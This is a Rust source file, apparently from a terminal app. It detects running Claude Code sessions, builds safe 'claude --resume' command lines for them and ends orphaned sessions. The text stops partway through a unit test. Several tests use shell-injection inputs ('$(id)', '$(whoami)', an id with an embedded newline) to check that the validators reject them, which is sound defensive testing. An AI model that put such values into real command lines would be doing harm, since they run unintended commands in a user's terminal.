//! Detect the Claude Code session running inside a pane, so a quit/relaunch
//! cycle can bring it back instead of losing it.
//!
//! Claude Code writes one JSON file per live process in `~/.claude/sessions/`,
//! named after its PID and holding the `sessionId` needed by `claude --resume`.
//! The file disappears when the process exits, so the lookup must happen while
//! the session is still alive — i.e. during the session snapshot, before
//! `pty::shutdown_all()` reaps the children.
//!
//! Mapping a pane to its session goes the other way round from what one might
//! expect: instead of listing a shell's children, we read the (short) list of
//! live Claude processes and walk each one's ancestry back up to a pane shell.
//! That costs a handful of syscalls and works even when `claude` sits under a
//! wrapper process rather than directly under the shell.

use std::collections::HashMap;
use std::path::PathBuf;
use std::time::{Duration, Instant};

use parking_lot::Mutex;

/// How far up the process tree to look for the pane's shell (claude → shell is
/// the normal case; the extra levels cover a wrapper script in between).
const MAX_ANCESTRY_DEPTH: usize = 3;

/// A session file records `startedAt` a moment after its process was exec'd,
/// so the two clocks are compared with slack. Measured drift is under a second.
const START_TIME_TOLERANCE_SECS: u64 = 30;

/// The scan is re-run at most this often. Snapshots happen on every autosave
/// (once per tab), so without this the same directory would be re-read dozens
/// of times per save for no reason.
const CACHE_TTL: Duration = Duration::from_secs(1);

static CACHE: Mutex<Option<(Instant, Scan)>> = Mutex::new(None);

/// One pass over `~/.claude/sessions/`, seen from the two angles that matter.
#[derive(Default)]
struct Scan {
    /// Ancestor PID → the session running under it, for "which conversation
    /// does this pane hold?".
    by_ancestor: HashMap<u32, Session>,
    /// Every conversation alive on this machine, whatever its process tree
    /// looks like, for "is this conversation already running somewhere?".
    /// Orphans are not in it.
    live_ids: Vec<String>,
    /// Conversation id → PID of the interactive sessions that lost their
    /// terminal: still running, but nobody can type into them or see them.
    orphans: HashMap<String, u32>,
}

/// What a live Claude Code session file tells us about the session.
#[derive(Clone, Debug, PartialEq, Eq)]
pub struct Session {
    /// Conversation id, the argument `claude --resume` expects.
    pub id: String,
    /// The Claude Code process itself, which may sit below a launcher script.
    pub pid: u32,
    /// Session name as set by Claude Code's `/rename`, absent until the user
    /// sets one. Claude Code never puts it in the terminal title, so reading
    /// the file is the only way to show it. A name Claude Code derived on its
    /// own does NOT count — see `parse_session_file`.
    pub name: Option<String>,
    /// The `name` field as Claude Code wrote it, derived or not: the address
    /// other Claude sessions give `SendMessage` / `ListAgents` ("myproject-f1").
    /// Unlike `name`, a derived one is kept, because it is exactly what a peer
    /// has to type to reach a session nobody renamed.
    pub peer_name: Option<String>,
    /// The `CLAUDE_CONFIG_DIR` the session runs under, `None` for the default
    /// `~/.claude`. A session started from another config dir (a launcher that
    /// points Claude Code at another account or a proxy) registers there, and
    /// `claude --resume` from the default dir would not find its transcript.
    pub config_dir: Option<String>,
    /// Background shells are still running: Claude Code sits at its prompt with
    /// no spinner in the title, yet closing the pane would kill that work. The
    /// file's `status` says `shell` then, where it says `idle` once they end.
    pub background_shells: bool,
}

/// The session registries to scan, each with the config dir it belongs to:
/// the default `~/.claude/sessions` (`None`), then the `sessions/` of every
/// `~/.claude-*` directory, where Claude Code keeps them when it runs with
/// `CLAUDE_CONFIG_DIR` pointed there.
fn sessions_dirs() -> Vec<(PathBuf, Option<String>)> {
    let home = PathBuf::from(std::env::var("HOME").unwrap_or_else(|_| ".".into()));
    let mut dirs = vec![(home.join(".claude/sessions"), None)];
    if let Ok(entries) = std::fs::read_dir(&home) {
        let mut extra: Vec<PathBuf> = entries
            .flatten()
            .map(|e| e.path())
            .filter(|p| p.file_name().and_then(|n| n.to_str()).is_some_and(|n| n.starts_with(".claude-")))
            .filter(|p| p.join("sessions").is_dir())
            .collect();
        extra.sort();
        for dir in extra {
            let Some(config) = dir.to_str().map(str::to_string).filter(|d| is_safe_config_dir(d)) else { continue };
            dirs.push((dir.join("sessions"), Some(config)));
        }
    }
    dirs
}

/// True if `dir` is safe to splice into a command line as `CLAUDE_CONFIG_DIR=…`:
/// an absolute path of plain characters, no `..`. Kova builds it from a
/// directory name it did not choose, so anything else is refused, not escaped.
pub(crate) fn is_safe_config_dir(dir: &str) -> bool {
    dir.starts_with('/')
        && !dir.split('/').any(|part| part == "..")
        && dir.bytes().all(|b| b.is_ascii_alphanumeric() || b"/._-".contains(&b))
}

/// Parent PID and start time (epoch seconds) of a live process.
fn proc_info(pid: u32) -> Option<(u32, u64)> {
    proc_bsdinfo(pid).map(|info| (info.pbi_ppid, info.pbi_start_tvsec))
}

/// True if `pid` still has a controlling terminal. `NODEV` (all bits set) is
/// what the kernel reports once the terminal is gone — `ps` prints it `??`.
fn has_terminal(pid: u32) -> bool {
    proc_bsdinfo(pid).is_some_and(|info| info.e_tdev != u32::MAX)
}

fn proc_bsdinfo(pid: u32) -> Option<libc::proc_bsdinfo> {
    unsafe {
        let mut info: libc::proc_bsdinfo = std::mem::zeroed();
        let ret = libc::proc_pidinfo(
            pid as i32,
            libc::PROC_PIDTBSDINFO,
            0,
            &mut info as *mut _ as *mut libc::c_void,
            std::mem::size_of::<libc::proc_bsdinfo>() as i32,
        );
        if ret <= 0 {
            return None;
        }
        Some(info)
    }
}

/// True if the session file describes an interactive session — one that
/// needs a terminal to be of any use. Headless runs (`claude -p`, the SDK)
/// never had one, so a missing terminal says nothing about them.
fn is_interactive_file(data: &str) -> bool {
    serde_json::from_str::<serde_json::Value>(data)
        .ok()
        .and_then(|json| json.get("kind").and_then(|v| v.as_str()).map(|k| k == "interactive"))
        .unwrap_or(false)
}

/// Read one `~/.claude/sessions/<pid>.json` body into the PID that owns it, the
/// epoch-second it started at, and the session it describes. `None` when the
/// file is not JSON or misses a field we cannot do without.
fn parse_session_file(data: &str) -> Option<(u32, u64, Session)> {
    let json = serde_json::from_str::<serde_json::Value>(data).ok()?;
    let pid = json.get("pid").and_then(|v| v.as_u64())? as u32;
    let id = json.get("sessionId").and_then(|v| v.as_str())?;
    if !is_safe_session_id(id) {
        // Never log the value itself: it would carry whatever it holds — control
        // characters included — into a log file someone later reads in a terminal.
        log::warn!("Ignoring Claude session file with a non-plain sessionId");
        return None;
    }
    let id = id.to_string();
    let started_at = json.get("startedAt").and_then(|v| v.as_u64())? / 1000;
    // `name` is absent until the session is named, and Claude Code accepts a
    // blank one, so an all-whitespace name counts as no name at all.
    //
    // A session nobody renamed still carries a name Claude Code made up from
    // the directory ("eko-e3"), flagged `nameSource: "derived"`. That one says
    // strictly less than the app's own title, so it must not shadow it: only a
    // name the user chose with /rename gets to name the pane.
    let derived = json.get("nameSource").and_then(|v| v.as_str()) == Some("derived");
    let peer_name = json
        .get("name")
        .and_then(|v| v.as_str())
        .map(str::trim)
        .filter(|n| !n.is_empty())
        .map(str::to_string);
    let name = peer_name.clone().filter(|_| !derived);
    let background_shells = json.get("status").and_then(|v| v.as_str()) == Some("shell");
    Some((
        pid,
        started_at,
        Session {
            id,
            pid,
            name,
            peer_name,
            config_dir: None,
            background_shells,
        },
    ))
}

/// Read `~/.claude/sessions/` once into a `Scan`: a map of "ancestor PID →
/// Claude session", so a pane finds its session by looking up its own shell
/// PID, plus the flat list of every live conversation id.
fn scan_uncached() -> Scan {
    let mut scan = Scan::default();
    for (dir, config_dir) in sessions_dirs() {
        scan_dir(&mut scan, &dir, config_dir);
    }
    scan
}

/// Add the live sessions registered in `dir` to `scan`.
fn scan_dir(scan: &mut Scan, dir: &std::path::Path, config_dir: Option<String>) {
    let Ok(entries) = std::fs::read_dir(dir) else {
        return;
    };
    let own_pid = std::process::id();

    for entry in entries.flatten() {
        let path = entry.path();
        if path.extension().and_then(|e| e.to_str()) != Some("json") {
            continue;
        }
        let Ok(data) = std::fs::read_to_string(&path) else { continue };
        let Some((pid, started_at, mut session)) = parse_session_file(&data) else { continue };
        session.config_dir = config_dir.clone();

        // The file is normally deleted when Claude Code exits, but one left
        // behind by a killed process would point at whatever later recycled
        // that PID. Identity is checked on the start time rather than the
        // process name: the executable is a version-numbered file
        // (~/.local/share/claude/versions/2.1.220), so its name is a version
        // string, not "claude".
        let Some((_, start_secs)) = proc_info(pid) else { continue };
        if start_secs.abs_diff(started_at) > START_TIME_TOLERANCE_SECS {
            log::debug!("Ignoring stale Claude session file {}", path.display());
            continue;
        }

        // An interactive session without a terminal outlived the pane it ran
        // in: nothing shows it and nothing can reach it any more. It counts as
        // closed, so the search palette offers it, and reopening it ends the
        // stranded process first (`end_orphan`).
        if !has_terminal(pid) && is_interactive_file(&data) {
            scan.orphans.insert(session.id.clone(), pid);
            continue;
        }

        // The id goes in before the ancestry walk: a conversation is alive
        // whether or not any pane turns out to own it.
        scan.live_ids.push(session.id.clone());

        let mut current = pid;
        for _ in 0..MAX_ANCESTRY_DEPTH {
            let Some((parent, _)) = proc_info(current) else { break };
            if parent <= 1 || parent == own_pid {
                break;
            }
            scan.by_ancestor.insert(parent, session.clone());
            current = parent;
        }
    }
}

/// Run the scan if the cached one has aged out, then hand `f` the current one.
fn with_scan<T>(f: impl FnOnce(&Scan) -> T) -> T {
    let mut cache = CACHE.lock();
    let fresh = match cache.as_ref() {
        Some((at, _)) => at.elapsed() < CACHE_TTL,
        None => false,
    };
    if !fresh {
        *cache = Some((Instant::now(), scan_uncached()));
    }
    // Just refreshed above, so the entry is there.
    f(cache.as_ref().map(|(_, scan)| scan).expect("a scan was just stored"))
}

/// Ids of every Claude Code conversation running on this machine right now.
///
/// Read straight from the session files rather than from what the panes report:
/// a pane only knows its conversation once the ancestry walk has linked the two
/// (`MAX_ANCESTRY_DEPTH` deep at most, and not at all during the first moments
/// of a session), and a conversation Kova failed to link is exactly the one it
/// must not offer to resume a second time. Two `claude --resume` on the same id
/// are not refused by Claude Code: both processes adopt the id and append to
/// the same transcript.
pub fn live_session_ids() -> Vec<String> {
    with_scan(|scan| scan.live_ids.clone())
}

/// Ids of the interactive conversations still running without a terminal.
pub fn orphan_session_ids() -> Vec<String> {
    with_scan(|scan| scan.orphans.keys().cloned().collect())
}

/// How long a stranded session gets to exit on SIGHUP before it is killed.
const ORPHAN_GRACE: Duration = Duration::from_millis(500);

/// End the process still holding `session_id` without a terminal, so that
/// reopening the conversation does not put two writers on its transcript.
/// Blocks for at most `ORPHAN_GRACE`. No-op when the session is not an orphan.
///
/// The scan is redone rather than read from the cache: the PID must be the one
/// that holds the conversation right now, not one recycled since.
pub fn end_orphan(session_id: &str) {
    let scan = scan_uncached();
    let Some(&pid) = scan.orphans.get(session_id) else { return };
    *CACHE.lock() = Some((Instant::now(), scan));
    let pid = pid as i32;
    let alive = || unsafe { libc::kill(pid, 0) } == 0;
    unsafe { libc::kill(pid, libc::SIGHUP) };
    let deadline = Instant::now() + ORPHAN_GRACE;
    while Instant::now() < deadline {
        std::thread::sleep(Duration::from_millis(25));
        if !alive() {
            log::info!("Stranded Claude session (pid {}) exited on SIGHUP", pid);
            return;
        }
    }
    unsafe { libc::kill(pid, libc::SIGKILL) };
    log::info!("Stranded Claude session (pid {}) killed before being reopened", pid);
}

/// The Claude Code session running under `shell_pid`, if any. Shared by the
/// session snapshot (which wants the id) and the pane title (which wants the
/// name), so both ride the same cached scan.
pub fn session_for_shell(shell_pid: u32) -> Option<Session> {
    with_scan(|scan| scan.by_ancestor.get(&shell_pid).cloned())
}

/// True if `id` is safe to splice into a command line.
///
/// The id comes from a file Kova does not write — and, on restore, from a session
/// file that may be older than this build. `resume_command` puts it in a line that
/// goes straight to the PTY, so a newline inside it would end the `claude` line and
/// run the rest on its own, no Enter needed. Claude Code writes a UUID here, so
/// anything outside `[A-Za-z0-9_-]` is refused rather than escaped.
pub(crate) fn is_safe_session_id(id: &str) -> bool {
    !id.is_empty()
        && id
            .bytes()
            .all(|b| b.is_ascii_alphanumeric() || b == b'-' || b == b'_')
}

/// Build the command line that reopens `session_id`, reusing the flags of the
/// command that started it where possible.
///
/// `claude --resume <id>` only finds the conversation from the directory it was
/// started in, so the caller must inject this into a pane restored with the
/// original cwd.
///
/// `config_dir` is the session's `CLAUDE_CONFIG_DIR` (`Session::config_dir`).
/// Such a session was started by a launcher, and the launcher may do more than
/// set the variable (start a proxy, pick a model): when the pane's last command
/// is a plain invocation of something other than `claude`, the conversation is
/// reopened through it, so that launcher must pass `--resume <id>` on to
/// Claude Code. Otherwise the line sets the variable itself.
///
/// `None` when the id is not one we are willing to type into a shell — the caller
/// falls back to whatever the pane was doing before.
pub fn resume_command(last_command: Option<&str>, session_id: &str, config_dir: Option<&str>) -> Option<String> {
    if !is_safe_session_id(session_id) {
        log::warn!("Refusing to build a resume line from a non-plain session id");
        return None;
    }
    if config_dir.is_some_and(|dir| !is_safe_config_dir(dir)) {
        log::warn!("Refusing to build a resume line from a non-plain config dir");
        return None;
    }
    let last = last_command.map(str::trim);
    if config_dir.is_some() {
        if let Some(launcher) = last.filter(|cmd| is_launcher_invocation(cmd)).map(strip_session_flags) {
            return Some(format!("{} --resume {}", launcher.join(" "), session_id));
        }
    }
    let base = last
        .filter(|cmd| is_claude_invocation(cmd))
        .map(|cmd| strip_session_flags(cmd))
        .filter(|tokens| !tokens.is_empty())
        .unwrap_or_else(|| vec!["claude".to_string()]);
    let env = config_dir.map(|dir| format!("CLAUDE_CONFIG_DIR={} ", dir)).unwrap_or_default();

    Some(format!("{}{} --resume {}", env, base.join(" "), session_id))
}

/// The config dir a closed conversation last ran under, `None` for the default
/// `~/.claude`: each dir keeps the prompts typed in it in its own `history.jsonl`,
/// with the conversation id on every line. A conversation resumed from another
/// dir since shows up in both, so the dir with the latest line wins.
///
/// Reads every history file, the default one included (tens of MB), so it is
/// for a pick the user just made, never for a frame.
pub fn config_dir_of(session_id: &str) -> Option<String> {
    let needle = format!("\"sessionId\":\"{}\"", session_id);
    let mut best: Option<(u64, Option<String>)> = None;
    for (sessions, config_dir) in sessions_dirs() {
        let Some(dir) = sessions.parent() else {
            continue;
        };
        let Some(latest) = latest_prompt_at(&dir.join("history.jsonl"), &needle) else {
            continue;
        };
        if best.as_ref().is_none_or(|(at, _)| latest > *at) {
            best = Some((latest, config_dir));
        }
    }
    best.and_then(|(_, config_dir)| config_dir)
}

/// Timestamp of the last line of a `history.jsonl` that contains `needle`.
/// Lines are tested as text first, so only the matching ones are parsed.
fn latest_prompt_at(path: &std::path::Path, needle: &str) -> Option<u64> {
    use std::io::BufRead;
    let file = std::fs::File::open(path).ok()?;
    std::io::BufReader::new(file)
        .lines()
        .map_while(Result::ok)
        .filter(|line| line.contains(needle))
        .filter_map(|line| {
            serde_json::from_str::<serde_json::Value>(&line)
                .ok()?
                .get("timestamp")?
                .as_u64()
        })
        .max()
}

/// What a launcher puts in the environment of the `claude` it starts to ask that
/// a restart reopen the conversation through it (`<launcher> --resume <id>`)
/// rather than with a bare `claude --resume`. A launcher that sets variables the
/// session depends on needs it: a bare resume comes back without them.
pub const RESUME_VIA_LAUNCHER_ENV: &str = "KOVA_RESUME_VIA_LAUNCHER=1";

/// Whether the Claude Code process `pid` (holding `session_id`) was started by a
/// launcher that asked for `RESUME_VIA_LAUNCHER_ENV`. A process's environment
/// never changes, so each (pid, session) is read once and remembered: the read
/// copies the whole argument area, too much for every snapshot.
pub fn resumes_via_launcher(pid: u32, session_id: &str) -> bool {
    static SEEN: Mutex<Option<HashMap<(u32, String), bool>>> = Mutex::new(None);
    let key = (pid, session_id.to_string());
    if let Some(known) = SEEN.lock().as_ref().and_then(|m| m.get(&key).copied()) {
        return known;
    }
    let found = process_environment(pid).is_some_and(|env| env.iter().any(|e| e == RESUME_VIA_LAUNCHER_ENV));
    let mut seen = SEEN.lock();
    let map = seen.get_or_insert_with(HashMap::new);
    // Dead processes leave their entries behind: a few bytes each, cleared
    // wholesale long before it matters.
    if map.len() > 1024 {
        map.clear();
    }
    map.insert(key, found);
    found
}

/// The environment of `pid`, via `KERN_PROCARGS2`. `None` when it cannot be
/// read (the process is gone, or belongs to another user).
fn process_environment(pid: u32) -> Option<Vec<String>> {
    let mut argmax: libc::c_int = 0;
    let mut size = std::mem::size_of::<libc::c_int>();
    let mut mib = [libc::CTL_KERN, libc::KERN_ARGMAX];
    let rc = unsafe {
        libc::sysctl(mib.as_mut_ptr(), 2, &mut argmax as *mut _ as *mut libc::c_void, &mut size, std::ptr::null_mut(), 0)
    };
    if rc != 0 || argmax <= 0 {
        return None;
    }
    let mut buf = vec![0u8; argmax as usize];
    let mut len = buf.len();
    let mut mib = [libc::CTL_KERN, libc::KERN_PROCARGS2, pid as libc::c_int];
    let rc = unsafe {
        libc::sysctl(mib.as_mut_ptr(), 3, buf.as_mut_ptr() as *mut libc::c_void, &mut len, std::ptr::null_mut(), 0)
    };
    if rc != 0 {
        return None;
    }
    parse_proc_environment(&buf[..len.min(buf.len())])
}

/// The environment strings of a `KERN_PROCARGS2` buffer: argc (i32), the
/// executable path, NUL padding, argc argument strings, then the environment,
/// up to the first empty string.
fn parse_proc_environment(buf: &[u8]) -> Option<Vec<String>> {
    let argc_bytes: [u8; 4] = buf.get(..4)?.try_into().ok()?;
    let argc = i32::from_ne_bytes(argc_bytes).max(0) as usize;
    let mut rest = &buf[4..];
    // The executable path, then the NULs that pad it.
    let end = rest.iter().position(|&b| b == 0)?;
    rest = &rest[end..];
    let start = rest.iter().position(|&b| b != 0)?;
    rest = &rest[start..];
    let mut strings = rest.split(|&b| b == 0);
    for _ in 0..argc {
        strings.next()?;
    }
    Some(
        strings
            .take_while(|s| !s.is_empty())
            .map(|s| String::from_utf8_lossy(s).into_owned())
            .collect(),
    )
}

/// The line that reopens `session_id` through the launcher the pane last ran
/// (`launcher-cmd --resume <id>`), for a session whose launcher asked for it
/// (`resumes_via_launcher`). `None` when the last command is not a plain
/// launcher call or the id is not plain: the caller falls back to the usual line.
pub fn launcher_resume_command(last_command: Option<&str>, session_id: &str) -> Option<String> {
    if !is_safe_session_id(session_id) {
        return None;
    }
    let cmd = last_command?.trim();
    if !is_launcher_invocation(cmd) {
        return None;
    }
    let line = strip_session_flags(cmd).join(" ");
    is_plain_launcher(&line).then(|| format!("{} --resume {}", line, session_id))
}

/// The launcher a session with its own config dir was started from, stripped of
/// its session flags (`deepseek-cc --resume abc` → `deepseek-cc`): what a saved
/// conversation keeps to be reopened the same way. `None` for a session in the
/// default dir, a plain `claude` line, or anything not plain text.
pub fn launcher(last_command: Option<&str>, config_dir: Option<&str>) -> Option<String> {
    config_dir?;
    let cmd = last_command?.trim();
    if !is_launcher_invocation(cmd) {
        return None;
    }
    let line = strip_session_flags(cmd).join(" ");
    (!line.is_empty() && is_plain_launcher(&line)).then_some(line)
}

/// True if `line` is safe to type as a launcher: words of plain characters.
/// It is read back from a file, so anything else (a control character, `$`,
/// a quote) is refused rather than escaped.
pub fn is_plain_launcher(line: &str) -> bool {
    !line.is_empty()
        && line
            .bytes()
            .all(|b| b.is_ascii_alphanumeric() || b" -_./,=:@+".contains(&b))
}

/// True if `cmd` is a plain command (no pipeline, no env prefix) whose program
/// is not `claude` itself: the launcher a session with its own config dir was
/// started from.
fn is_launcher_invocation(cmd: &str) -> bool {
    let Some(first) = cmd.split_whitespace().next() else { return false };
    !is_claude_invocation(cmd)
        && !cmd.contains('|')
        && !cmd.contains(';')
        && !cmd.contains('&')
        && !first.contains('=')
}

/// True if `cmd` starts with a plain `claude` invocation (no alias, no env
/// prefix, no pipeline) — the only shape we can safely rewrite.
fn is_claude_invocation(cmd: &str) -> bool {
    let Some(first) = cmd.split_whitespace().next() else { return false };
    if cmd.contains('|') || cmd.contains(';') || cmd.contains('&') {
        return false;
    }
    first == "claude" || first.ends_with("/claude")
}

/// Claude Code options that take a value: the token after them is that value,
/// never the prompt. Variadic ones (`--add-dir a b`) keep only their first value.
const CLAUDE_VALUE_FLAGS: [&str; 34] = [
    "--add-dir", "--agent", "--agents", "--allowedTools", "--allowed-tools",
    "--append-system-prompt", "--append-system-prompt-file", "--autocompact", "--betas",
    "--debug-file", "--disallowedTools", "--disallowed-tools", "--effort", "--environment",
    "--fallback-model", "--file", "--input-format", "--json-schema", "--max-budget-usd",
    "--mcp-config", "--model", "-n", "--name", "--output-format", "--permission-mode",
    "--permission-prompts", "--plugin-dir", "--plugin-url", "--setting-sources", "--settings",
    "--system-prompt", "--system-prompt-file", "--system-prompt-snapshot", "--tools",
];

/// Split a command line into words the way the shell would, each word kept as
/// written (quotes included), so a quoted prompt is one word, not several.
fn shell_words(cmd: &str) -> Vec<String> {
    let mut words = Vec::new();
    let mut word = String::new();
    let mut quote: Option<char> = None;
    let mut chars = cmd.chars();
    while let Some(c) = chars.next() {
        match quote {
            Some(q) => {
                word.push(c);
                if c == q {
                    quote = None;
                } else if c == '\\' && q == '"' {
                    if let Some(next) = chars.next() {
                        word.push(next);
                    }
                }
            }
            None if c.is_whitespace() => {
                if !word.is_empty() {
                    words.push(std::mem::take(&mut word));
                }
            }
            None => {
                word.push(c);
                if c == '\'' || c == '"' {
                    quote = Some(c);
                } else if c == '\\' {
                    if let Some(next) = chars.next() {
                        word.push(next);
                    }
                }
            }
        }
    }
    if !word.is_empty() {
        words.push(word);
    }
    words
}

/// Drop the flags that select a conversation, so appending `--resume <id>`
/// cannot collide with what the previous invocation already carried, and the
/// prompt the pane was started with (`claude "/coach" …`): resuming must not
/// show it again, and once saved it would come back at every relaunch.
///
/// `known_flags`: the command is `claude` itself, whose options are known, so
/// every word that is not an option or an option's value is a prompt. A
/// launcher's options are not known; there only a quoted word counts as one.
fn strip_session_flags_of(cmd: &str, known_flags: bool) -> Vec<String> {
    let mut words = shell_words(cmd).into_iter();
    let mut out: Vec<String> = words.next().into_iter().collect();
    let mut skip_value = false;
    let mut takes_value = false;

    for word in words {
        let is_flag = word.starts_with('-');
        if skip_value {
            skip_value = false;
            // A flag follows: the previous option had no value after all.
            if !is_flag {
                continue;
            }
        }
        if takes_value {
            takes_value = false;
            if !is_flag {
                out.push(word);
                continue;
            }
        }
        match word.as_str() {
            "-r" | "--resume" | "--session-id" | "--from-pr" => skip_value = true,
            "-c" | "--continue" | "--fork-session" => {}
            w if is_flag => {
                takes_value = known_flags && CLAUDE_VALUE_FLAGS.contains(&w);
                out.push(word);
            }
            w if known_flags || w.starts_with('"') || w.starts_with('\'') => {} // the prompt
            _ => out.push(word),
        }
    }
    out
}

fn strip_session_flags(cmd: &str) -> Vec<String> {
    strip_session_flags_of(cmd, is_claude_invocation(cmd))
}

/// Whether Claude Code wrote a transcript for `session_id`, under
/// `<config dir>/projects/<slug>/<id>.jsonl` (`~/.claude` when `config_dir` is
/// `None`).
///
/// Claude Code registers a session as soon as it starts but writes nothing to
/// disk before the first message: a `claude` opened and left empty has an id
/// that `claude --resume` answers with "No conversation found". Every slug is
/// looked at, not only the one of the pane's cwd, so a session whose cwd moved
/// is not taken for empty.
pub fn has_transcript(home: &std::path::Path, session_id: &str, config_dir: Option<&str>) -> bool {
    let base = config_dir.map(PathBuf::from).unwrap_or_else(|| home.join(".claude"));
    let file = format!("{}.jsonl", session_id);
    let Ok(slugs) = std::fs::read_dir(base.join("projects")) else {
        return false;
    };
    slugs.flatten().any(|slug| slug.path().join(&file).is_file())
}

/// The `claude …` line of `last_command` without its session flags, for a pane
/// whose conversation cannot be resumed: it comes back with a fresh `claude`
/// rather than a `--resume` that is bound to fail. `None` when the command is
/// not a plain call to Claude Code.
pub fn fresh_command(last_command: &str) -> Option<String> {
    let cmd = last_command.trim();
    if !is_claude_invocation(cmd) {
        return None;
    }
    let words = strip_session_flags(cmd);
    (!words.is_empty()).then(|| words.join(" "))
}

#[cfg(test)]
mod tests {
    use super::*;

    #[test]
    fn the_environment_is_read_after_the_arguments() {
        let mut buf = 2i32.to_ne_bytes().to_vec();
        buf.extend_from_slice(b"/usr/bin/claude\0\0\0claude\0KOVA_RESUME_VIA_LAUNCHER=1\0HOME=/h\0X=1\0\0junk\0");
        // argv[1] looks like the variable: it must not be taken for the environment.
        assert_eq!(parse_proc_environment(&buf).unwrap(), vec!["HOME=/h", "X=1"]);
        let mut one = 1i32.to_ne_bytes().to_vec();
        one.extend_from_slice(b"/c\0claude\0KOVA_RESUME_VIA_LAUNCHER=1\0\0");
        assert_eq!(parse_proc_environment(&one).unwrap(), vec![RESUME_VIA_LAUNCHER_ENV]);
        assert!(parse_proc_environment(&[1, 0]).is_none());
    }

    #[test]
    fn our_own_environment_is_readable() {
        let env = process_environment(std::process::id()).expect("own environment");
        assert!(env.iter().any(|e| e.starts_with("PATH=")), "{:?}", env.len());
        assert!(!resumes_via_launcher(std::process::id(), "self") || std::env::var("KOVA_RESUME_VIA_LAUNCHER").as_deref() == Ok("1"));
    }

    #[test]
    fn a_launcher_that_asked_for_it_reopens_the_conversation() {
        assert_eq!(
            launcher_resume_command(Some("bot-cli session"), "abc").as_deref(),
            Some("bot-cli session --resume abc")
        );
        // After one restart the pane's last command is the line Kova typed, notice included.
        assert_eq!(
            launcher_resume_command(Some("bot-cli session --resume old '[Kova] Kova restarted: x'"), "abc").as_deref(),
            Some("bot-cli session --resume abc")
        );
        for last in [None, Some("claude --model x"), Some("FOO=1 bot-cli"), Some("bot-cli | tee log"), Some("bot-cli $(id)")] {
            assert_eq!(launcher_resume_command(last, "abc"), None, "{:?}", last);
        }
        assert_eq!(launcher_resume_command(Some("bot-cli session"), "abc\nid"), None);
    }

    #[test]
    fn the_latest_prompt_of_a_conversation_is_found_by_its_id() {
        let path = std::env::temp_dir().join(format!("kova-history-{}.jsonl", std::process::id()));
        std::fs::write(
            &path,
            concat!(
                r#"{"display":"a","timestamp":10,"sessionId":"abc"}"#,
                "\n",
                r#"{"display":"b","timestamp":30,"sessionId":"other"}"#,
                "\n",
                r#"{"display":"c","timestamp":20,"sessionId":"abc"}"#,
                "\n",
                "not json at all\n",
            ),
        )
        .unwrap();
        assert_eq!(latest_prompt_at(&path, r#""sessionId":"abc""#), Some(20));
        assert_eq!(latest_prompt_at(&path, r#""sessionId":"missing""#), None);
        let _ = std::fs::remove_file(&path);
    }

    #[test]
    fn the_launcher_is_kept_without_its_session_flags() {
        let dir = Some("/Users/x/.claude-deepseek");
        assert_eq!(
            launcher(Some("deepseek-cc --resume abc"), dir).as_deref(),
            Some("deepseek-cc")
        );
        assert_eq!(
            launcher(Some("deepseek-cc --mcp a,b"), dir).as_deref(),
            Some("deepseek-cc --mcp a,b")
        );
        // Default config dir, or a plain claude line: nothing to keep.
        assert_eq!(launcher(Some("deepseek-cc"), None), None);
        assert_eq!(launcher(Some("claude --model x"), dir), None);
        assert_eq!(launcher(Some("deepseek-cc $(whoami)"), dir), None);
        assert_eq!(launcher(None, dir), None);
    }

    /// Manual check against the live machine — the detection depends on Claude
    /// Code's on-disk layout, which no unit test can stand in for. Run it with
    /// at least one Claude Code session open:
    ///   cargo test -- --ignored --nocapture claude_sessions_are_detected
    #[test]
    #[ignore]
    fn claude_sessions_are_detected_on_this_machine() {
        let scan = scan_uncached();
        for (pid, session) in &scan.by_ancestor {
            println!("  pid {} → {} ({:?})", pid, session.id, session.name);
        }
        println!("  live ids: {:?}", scan.live_ids);
        assert!(!scan.by_ancestor.is_empty(), "no live Claude Code session found");
        assert!(
            scan.live_ids.len() >= scan.by_ancestor.values().count().min(1),
            "a scan with panes attached must list live ids too"
        );
    }

    /// Shape of a real file, taken from a live session.
    const LIVE_FILE: &str = r#"{"pid":10487,"sessionId":"430e0c8f","cwd":"/Users/x/projects/app",
        "startedAt":1786280230040,"version":"2.1.226","kind":"interactive",
        "entrypoint":"cli","name":"images","nameSource":"user","status":"busy"}"#;

    #[test]
    fn only_an_interactive_session_can_be_stranded() {
        assert!(is_interactive_file(LIVE_FILE));
        assert!(!is_interactive_file(r#"{"pid":1,"kind":"print"}"#));
        assert!(!is_interactive_file(r#"{"pid":1}"#));
        assert!(!is_interactive_file("not json"));
    }

    #[test]
    fn this_test_process_is_seen_with_or_without_a_terminal() {
        // Whatever runs the tests, the answer must come from the kernel, and
        // a PID that does not exist has no terminal.
        let _ = has_terminal(std::process::id());
        assert!(!has_terminal(u32::MAX / 2));
    }

    #[test]
    fn session_file_yields_pid_start_and_name() {
        let (pid, started_at, session) = parse_session_file(LIVE_FILE).unwrap();
        assert_eq!(pid, 10487);
        assert_eq!(started_at, 1786280230); // milliseconds → seconds
        assert_eq!(session.id, "430e0c8f");
        assert_eq!(session.name.as_deref(), Some("images"));
    }

    #[test]
    fn only_the_shell_status_reports_background_shells() {
        let with = |status: &str| {
            let data = format!(r#"{{"pid":1,"sessionId":"abc","startedAt":1000,"status":"{status}"}}"#);
            parse_session_file(&data).unwrap().2.background_shells
        };
        assert!(with("shell"));
        assert!(!with("idle"));
        assert!(!with("busy"));
        let no_status = r#"{"pid":1,"sessionId":"abc","startedAt":1000}"#;
        assert!(!parse_session_file(no_status).unwrap().2.background_shells);
    }

    #[test]
    fn session_never_renamed_has_no_name() {
        let data = r#"{"pid":1,"sessionId":"abc","startedAt":1000}"#;
        assert_eq!(parse_session_file(data).unwrap().2.name, None);
    }

    #[test]
    fn name_claude_derived_from_the_directory_counts_as_no_name() {
        // Shape of a live never-renamed session: the name is the directory plus
        // a suffix, and it must not shadow the pane's real title.
        let data = r#"{"pid":1,"sessionId":"abc","startedAt":1000,
            "cwd":"/Users/x/eko","name":"eko-e3","nameSource":"derived"}"#;
        assert_eq!(parse_session_file(data).unwrap().2.name, None);
    }

    #[test]
    fn derived_name_is_still_the_peer_address() {
        // The pane title ignores a derived name, but it is the name another
        // session passes to SendMessage, so `peer_name` keeps it.
        let data = r#"{"pid":1,"sessionId":"abc","startedAt":1000,
            "cwd":"/Users/x/myproject","name":"myproject-f1","nameSource":"derived"}"#;
        let session = parse_session_file(data).unwrap().2;
        assert_eq!(session.name, None);
        assert_eq!(session.peer_name.as_deref(), Some("myproject-f1"));
    }

    #[test]
    fn renamed_session_has_the_same_name_and_peer_name() {
        let session = parse_session_file(LIVE_FILE).unwrap().2;
